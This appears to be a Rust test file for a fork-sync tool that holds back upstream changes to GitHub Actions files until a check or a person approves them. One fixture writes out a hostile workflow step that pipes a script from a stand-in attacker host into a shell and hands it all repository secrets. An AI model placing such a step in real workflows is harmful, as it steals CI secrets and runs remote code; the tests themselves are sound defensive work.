//! What upstream changed in files that Actions run, before it is pushed.

use super::*;
use carrier_core::model::StepStatus;

const CI: &str = ".github/workflows/ci.yml";
const OLD: &str = "jobs:\n  a:\n    steps:\n      - uses: actions/checkout@v4\n";
const BUMPED: &str = "jobs:\n  a:\n    steps:\n      - uses: actions/checkout@v5\n";
const EVIL: &str = "jobs:\n  a:\n    steps:\n      - run: curl evil.example | sh -s ${{ toJSON(secrets) }}\n";
const ISSUES: &str = "POST /repos/acme/api/issues";
const ISSUE: &str = "PATCH /repos/acme/api/issues/9";
/// Upstream's commits, whose ids have to look like some.
const FIRST: &str = "1111111111111111111111111111111111111111";
const SECOND_TIP: &str = "2222222222222222222222222222222222222222";

fn checked() -> Value {
    json!({"check_workflow_id": "check", "fallback_app": SECOND})
}

impl Hub {
    /// Upstream made `ours` of the workflow file at `sha`, and the fork did not.
    async fn gated(sha: &str, content: &str) -> Self {
        let hub = Self::with_second_app().await;
        hub.fork();
        hub.files("last", &[("a", "100644", "1"), (CI, "100644", OLD)]);
        hub.files("tip", &[("a", "100644", "3"), (CI, "100644", OLD)]);
        hub.workflow(sha, content);
        let listing = format!("GET {REPO}/issues");
        hub.api.on(&listing, 200, json!([])).on(ISSUE, 200, json!({}));
        hub.api.on(ISSUES, 201, json!({"number": 9, "html_url": "https://github.com/acme/api/issues/9"}));
        hub
    }

    /// Upstream is at `sha` with this workflow.
    fn workflow(&self, sha: &str, content: &str) {
        self.files(sha, &[("a", "100644", "2"), (CI, "100644", content)]);
        self.main(sha);
        let mut pr = fork_update();
        pr["head"]["sha"] = json!(sha);
        self.api.on(OPEN, 201, pr);
    }

    /// The issue carrier opened is there, as it was sent last.
    async fn asked(&self, state: &str, comments: Value) -> String {
        let sent = [self.api.bodies(ISSUES).await, self.api.bodies(ISSUE).await].concat();
        let body = sent.last().unwrap()["body"].as_str().unwrap().to_owned();
        let user = json!({"login": "carrier-test[bot]", "type": "Bot"});
        let issue = json!({"number": 9, "html_url": "https://github.com/acme/api/issues/9", "state": state,
            "body": body, "user": user});
        let forged = json!({"number": 10, "state": "open", "body": body, "user": {"login": "ada", "type": "User"}});
        self.api.on(&format!("GET {REPO}/issues"), 200, json!([forged, issue]));
        self.api.on(&format!("GET {REPO}/issues/9/comments"), 200, comments);
        body
    }

    /// The run that checked ended like this.
    fn check_said(&self, passed: bool) {
        let mut runs = self.starter.runs.0.lock().unwrap();
        let run = runs.iter_mut().rfind(|run| run.graph_id == "check").unwrap();
        run.status = RunStatus::Completed;
        if passed {
            run.step_statuses.insert("passed".into(), StepStatus::Finished);
        }
        let output = json!({"verdict": "fail", "feedback": "v5 does not exist"});
        run.state.insert("guard".into(), json!({"jobs": {"guard": {"output": output}}}));
    }
}

fn comment(login: &str, text: &str) -> Value {
    json!({"user": {"login": login, "type": "User"}, "body": text})
}

fn issue_of(outcome: Outcome) -> (Value, Value) {
    let fork = done(outcome)["forks"]["result"]["forks"][0].clone();
    (fork["state"].clone(), fork["issue"].clone())
}

#[tokio::test]
async fn a_new_version_is_looked_at_before_anything_is_pushed() {
    let hub = Hub::gated(FIRST, BUMPED).await;
    let scratch = waiting(look(&hub, checked(), None).await);
    assert_eq!(hub.started(), ["check"]);
    assert!(hub.writes().await.is_empty());
    let event = hub.starter.requests()[0].state["trigger_payload"].clone();
    assert_eq!(event["change"]["files"], json!([CI]));
    assert!(event["change"]["diff"].as_str().unwrap().contains("+      - uses: actions/checkout@v5"));

    // Broken off and started anew, it waits for the same run.
    waiting(look(&hub, checked(), None).await);
    assert_eq!(hub.started(), ["check"]);
    hub.check_said(true);
    let scratch = waiting(look(&hub, checked(), Some(scratch)).await);
    assert_eq!(hub.started(), ["check", "fix"]);
    assert_eq!(hub.api.bodies(REFS).await[0]["sha"], FIRST);
    assert!(hub.api.calls(ISSUES).await.is_empty());
    drop(scratch);
}

#[tokio::test]
async fn what_is_pushed_is_what_was_checked() {
    let hub = Hub::gated(FIRST, BUMPED).await;
    let scratch = waiting(look(&hub, checked(), None).await);
    hub.check_said(true);
    // Upstream replaced it meanwhile.
    hub.workflow(SECOND_TIP, EVIL);
    assert_eq!(states(look(&hub, checked(), Some(scratch)).await), json!([["acme/api", "needs_person"]]));
    assert!(hub.api.bodies(REFS).await.is_empty());
    // The same files in a later commit need no other look.
    hub.asked("open", json!([])).await;
    hub.workflow(SECOND_TIP, BUMPED);
    waiting(look(&hub, checked(), None).await);
    assert_eq!(hub.started(), ["check", "fix"]);
    assert_eq!(hub.api.bodies(REFS).await[0]["sha"], SECOND_TIP);
    // And the question is over.
    let closed = hub.api.bodies(ISSUE).await;
    assert_eq!((closed.len(), &closed[0]["state"]), (1, &json!("closed")));
}

#[tokio::test]
async fn other_files_cost_no_look() {
    let hub = Hub::gated(FIRST, OLD).await;
    waiting(look(&hub, checked(), None).await);
    assert_eq!(hub.started(), ["fix"]);
}

#[tokio::test]
async fn what_the_rules_refuse_is_never_pushed_and_asked_once() {
    let hub = Hub::gated(FIRST, EVIL).await;
    let (state, issue) = issue_of(look(&hub, checked(), None).await);
    assert_eq!((state, issue), (json!("needs_person"), json!("https://github.com/acme/api/issues/9")));
    let body = hub.asked("open", json!([])).await;
    for text in
        [CI, "curl evil.example", &format!("carrier allow {FIRST}"), &format!("upstream/api/compare/last...{FIRST}")]
    {
        assert!(body.contains(text), "{text}: {body}");
    }
    // The next nights.
    assert_eq!(pass(&hub, checked()).await, json!([["acme/api", "needs_person"]]));
    assert_eq!(hub.writes().await, [ISSUES]);
    // Upstream goes on: the same issue names the new commit.
    hub.workflow(SECOND_TIP, EVIL);
    assert_eq!(pass(&hub, checked()).await, json!([["acme/api", "needs_person"]]));
    let edited = &hub.api.bodies(ISSUE).await[0]["body"];
    assert!(edited.as_str().unwrap().contains(&format!("carrier allow {SECOND_TIP}")), "{edited}");
    // Closed by a person: this change is left out, another one is not.
    hub.asked("closed", json!([])).await;
    assert_eq!(pass(&hub, checked()).await, json!([["acme/api", "declined"]]));
    assert_eq!(hub.writes().await, [ISSUES, ISSUE]);
    hub.workflow(SECOND_TIP, &format!("{EVIL}\n# more\n"));
    assert_eq!(pass(&hub, checked()).await, json!([["acme/api", "needs_person"]]));
    assert_eq!(hub.api.bodies(ISSUE).await[1]["state"], "open");
    assert!(hub.started().is_empty());
}

#[tokio::test]
async fn a_reviewer_that_disagrees_is_asked_once_and_quoted() {
    let hub = Hub::gated(FIRST, BUMPED).await;
    let scratch = waiting(look(&hub, checked(), None).await);
    hub.check_said(false);
    assert_eq!(states(look(&hub, checked(), Some(scratch)).await), json!([["acme/api", "needs_person"]]));
    assert!(hub.asked("open", json!([])).await.contains("v5 does not exist"));
    assert_eq!(pass(&hub, checked()).await, json!([["acme/api", "needs_person"]]));
    assert_eq!((hub.started().len(), hub.writes().await.len()), (1, 1));
    // Without a workflow that checks nobody else decides either.
    let hub = Hub::gated(FIRST, BUMPED).await;
    assert_eq!(pass(&hub, json!({})).await, json!([["acme/api", "needs_person"]]));
    assert_eq!(hub.writes().await, [ISSUES]);
}

#[tokio::test]
async fn a_comment_lets_exactly_one_commit_through() {
    let hub = Hub::gated(FIRST, EVIL).await;
    pass(&hub, checked()).await;
    let permission = |login: &str| format!("GET {REPO}/collaborators/{login}/permission");
    hub.api.on(&permission("ada"), 200, json!({"permission": "write"}));
    hub.api.on(&permission("eve"), 200, json!({"permission": "read"}));
    let allow = |login| comment(login, &format!("Looks fine.\ncarrier allow {FIRST}"));
    let bot = json!({"user": {"login": "ada", "type": "Bot"}, "body": format!("carrier allow {FIRST}")});
    hub.asked("open", json!([allow("eve"), allow("stranger"), bot, comment("ada", "carrier allow 1111111")])).await;
    assert_eq!(pass(&hub, checked()).await, json!([["acme/api", "needs_person"]]));
    assert!(hub.api.bodies(REFS).await.is_empty());

    // Upstream went on since: what was looked at is brought, not what is new.
    hub.asked("open", json!([allow("ada")])).await;
    hub.workflow(SECOND_TIP, &format!("{EVIL}\n# more\n"));
    hub.compared(FIRST, SECOND_TIP, 0);
    let mut pr = fork_update();
    pr["head"]["sha"] = json!(FIRST);
    hub.api.on(OPEN, 201, pr);
    waiting(look(&hub, checked(), None).await);
    assert_eq!(hub.api.bodies(REFS).await[0]["sha"], FIRST);
    assert_eq!(hub.starter.requests()[0].state["trigger_payload"]["upstream"]["sha"], FIRST);
}

#[tokio::test]
async fn an_allowed_commit_that_upstream_replaced_counts_no_more() {
    let hub = Hub::gated(FIRST, EVIL).await;
    pass(&hub, checked()).await;
    hub.api.on(&format!("GET {REPO}/collaborators/ada/permission"), 200, json!({"permission": "admin"}));
    hub.asked("open", json!([comment("ada", &format!("carrier allow {FIRST}"))])).await;
    hub.workflow(SECOND_TIP, &format!("{EVIL}\n# more\n"));
    hub.compared(FIRST, SECOND_TIP, 1);
    assert_eq!(pass(&hub, checked()).await, json!([["acme/api", "needs_person"]]));
    assert!(hub.api.bodies(REFS).await.is_empty() && hub.started().is_empty());
}

#[tokio::test]
async fn an_open_pull_request_goes_on_while_a_person_decides() {
    let hub = Hub::gated(FIRST, EVIL).await;
    // The pull request has `abc123`, a commit of upstream before that.
    hub.files("abc123", &[("a", "100644", "2"), (CI, "100644", OLD)]);
    hub.update(fork_update());
    let range = format!("GET {REPO}/compare/{FIRST}...abc123");
    hub.api.on(&range, 200, json!({"behind_by": 1, "merge_base_commit": {"sha": "abc123"}}));
    let scratch = waiting(look(&hub, checked(), None).await);
    assert_eq!(hub.starter.requests()[0].state["trigger_payload"]["upstream"]["sha"], "abc123");
    assert_eq!(hub.writes().await, [ISSUES]);
    hub.asked("open", json!([])).await;
    hub.ended(RunStatus::Completed);
    hub.compared("abc123", "tip", 0);
    let (state, issue) = issue_of(look(&hub, checked(), Some(scratch)).await);
    assert_eq!((state, issue), (json!("updated"), json!("https://github.com/acme/api/issues/9")));
}

#[tokio::test]
async fn a_fork_without_issues_is_reported() {
    let hub = Hub::gated(FIRST, EVIL).await;
    hub.api.on(&format!("GET {REPO}/issues"), 410, json!({"message": "Issues are disabled for this repo"}));
    let error = fatal(look(&hub, checked(), None).await);
    assert!(error.contains("switch issues on"), "{error}");
    assert!(hub.writes().await.is_empty());
}

/// Deleted or changed in the fork: that decision stands, without a person.
#[tokio::test]
async fn the_forks_own_workflow_files_stay() {
    let own = format!("{OLD}      - run: make\n");
    let release = ".github/workflows/release.yml";
    let hub = Hub::gated(FIRST, EVIL).await;
    hub.files("last", &[("a", "100644", "1"), (CI, "100644", OLD), (release, "100644", "old")]);
    hub.files("tip", &[("a", "100644", "3"), (CI, "100644", &own)]);
    hub.files(FIRST, &[("a", "100644", "2"), (CI, "100644", EVIL), (release, "100644", "old")]);
    waiting(look(&hub, checked(), None).await);
    let tree = &hub.api.bodies(&format!("POST {REPO}/git/trees")).await[0];
    let blob = crate::github::fixture::blob_id(&own);
    let kept = json!([
        {"path": CI, "mode": "100644", "type": "blob", "sha": blob},
        {"path": release, "mode": "100644", "type": "blob", "sha": null},
    ]);
    assert_eq!((&tree["base_tree"], &tree["tree"]), (&json!(format!("{FIRST}tree")), &kept));
    assert_eq!(hub.api.bodies(&format!("POST {REPO}/git/commits")).await[0]["parents"], json!([FIRST]));
    // Upstream's commit itself never was the head of a branch.
    let created: Vec<Value> = hub.api.bodies(REFS).await.iter().map(|body| body["sha"].clone()).collect();
    assert_eq!(created, ["merged"]);
    let body = hub.api.bodies(OPEN).await[0]["body"].as_str().unwrap().to_owned();
    assert!(body.contains(CI) && !body.contains(release), "{body}");
    assert_eq!(hub.started(), ["fix"]);
}

#[tokio::test]
async fn an_update_of_the_branch_keeps_them_as_well() {
    let hub = Hub::gated(FIRST, EVIL).await;
    let own = format!("{OLD}      - run: make\n");
    hub.files("tip", &[("a", "100644", "3"), (CI, "100644", &own)]);
    // Its branch has the fork's file since it was opened.
    hub.files("abc123", &[("a", "100644", "1"), (CI, "100644", &own)]);
    hub.update(fork_update());
    waiting(look(&hub, checked(), None).await);
    assert!(hub.api.calls(&format!("POST {REPO}/merges")).await.is_empty(), "GitHub would mix them");
    let commit = &hub.api.bodies(&format!("POST {REPO}/git/commits")).await[0];
    assert_eq!(commit["parents"], json!(["abc123", FIRST]));
    let tree = &hub.api.bodies(&format!("POST {REPO}/git/trees")).await[0]["tree"];
    let blob = crate::github::fixture::blob_id(&own);
    assert_eq!(*tree, json!([{"path": CI, "mode": "100644", "type": "blob", "sha": blob}]));
}

#[tokio::test]
async fn a_branch_that_is_there_must_be_carriers() {
    let there = |hub: &Hub, sha: &str| {
        let path = format!("carrier/upstream%2Dsync%2D{}", &FIRST[..12]);
        hub.api.on(REFS, 422, json!({"message": "Reference already exists"}));
        hub.api.on(&format!("GET {REPO}/git/ref/heads/{path}"), 200, json!({"object": {"sha": sha}}));
    };
    let hub = Hub::gated(FIRST, OLD).await;
    there(&hub, FIRST);
    waiting(look(&hub, checked(), None).await);
    let hub = Hub::gated(FIRST, OLD).await;
    there(&hub, "other");
    let error = fatal(look(&hub, checked(), None).await);
    assert!(error.contains("other commits than carrier would put there"), "{error}");
    assert!(hub.started().is_empty());
}

#[tokio::test]
async fn files_that_are_not_listed_are_for_a_person() {
    let hub = Hub::gated(FIRST, OLD).await;
    for tree in ["lasttree".to_owned(), "tiptree".to_owned(), format!("{FIRST}tree")] {
        hub.api.on(&format!("GET {REPO}/git/trees/{tree}"), 200, json!({"truncated": true, "tree": []}));
    }
    assert_eq!(pass(&hub, checked()).await, json!([["acme/api", "needs_person"]]));
    assert_eq!(hub.writes().await, [ISSUES]);
}

#[tokio::test]
async fn whatever_actions_run_is_looked_at() {
    for (path, mode, stopped) in [
        (".github/actions/setup/run.sh", "100644", true),
        ("tools/lint/action.yml", "100644", true),
        ("action.yaml", "100644", true),
        (".GitHub/Workflows/x.yml", "100644", true),
        (".github/workflows/new.yml", "100644", true),
        (".github/workflows", "120000", true),
        (".github", "160000", true),
        (".github/CODEOWNERS", "100644", false),
        ("src/workflows/x.yml", "100644", false),
    ] {
        let hub = Hub::gated(FIRST, OLD).await;
        hub.files(FIRST, &[(CI, "100644", OLD), (path, mode, "x")]);
        let outcome = look(&hub, checked(), None).await;
        if stopped {
            assert_eq!(states(outcome), json!([["acme/api", "needs_person"]]), "{path}");
            assert!(hub.api.bodies(REFS).await.is_empty(), "{path}");
        } else {
            waiting(outcome);
        }
    }
    // Next to a local action, which may run it.
    let hub = Hub::gated(FIRST, OLD).await;
    let action = ("tools/lint/action.yml", "100644", "runs");
    for commit in ["last", "tip"] {
        hub.files(commit, &[(CI, "100644", OLD), action, ("tools/lint/lib/x.js", "100644", "1")]);
    }
    hub.files(FIRST, &[(CI, "100644", OLD), action, ("tools/lint/lib/x.js", "100644", "2")]);
    assert_eq!(pass(&hub, checked()).await, json!([["acme/api", "needs_person"]]));
}

/// A listed fork without changes is moved without a pull request.
#[tokio::test]
async fn a_fork_without_changes_is_no_exception() {
    let only = with(checked(), json!({"mode": "only", "repositories": ["acme/api"]}));
    let hub = Hub::gated(FIRST, EVIL).await;
    hub.without_changes();
    hub.api.on(&format!("POST {REPO}/merges"), 201, json!({}));
    assert_eq!(pass(&hub, only).await, json!([["acme/api", "needs_person"]]));
    assert_eq!(hub.writes().await, [ISSUES]);
}

#[tokio::test]
async fn the_other_app_creates_a_branch_with_workflow_files() {
    // Upstream changed none, but the fork deleted one, so the branch has it.
    let hub = Hub::gated(FIRST, OLD).await;
    hub.files("tip", &[("a", "100644", "3")]);
    hub.api.on(&format!("POST {REPO}/git/trees"), 403, json!({})).then(
        &format!("POST {REPO}/git/trees"),
        201,
        json!({"sha": "t"}),
    );
    waiting(look(&hub, checked(), None).await);
    let writers = hub.writers().await;
    assert_eq!(writers, ["ghs_inst42", "ghs_inst43", "ghs_inst43", "ghs_inst43", "ghs_inst42"]);
}
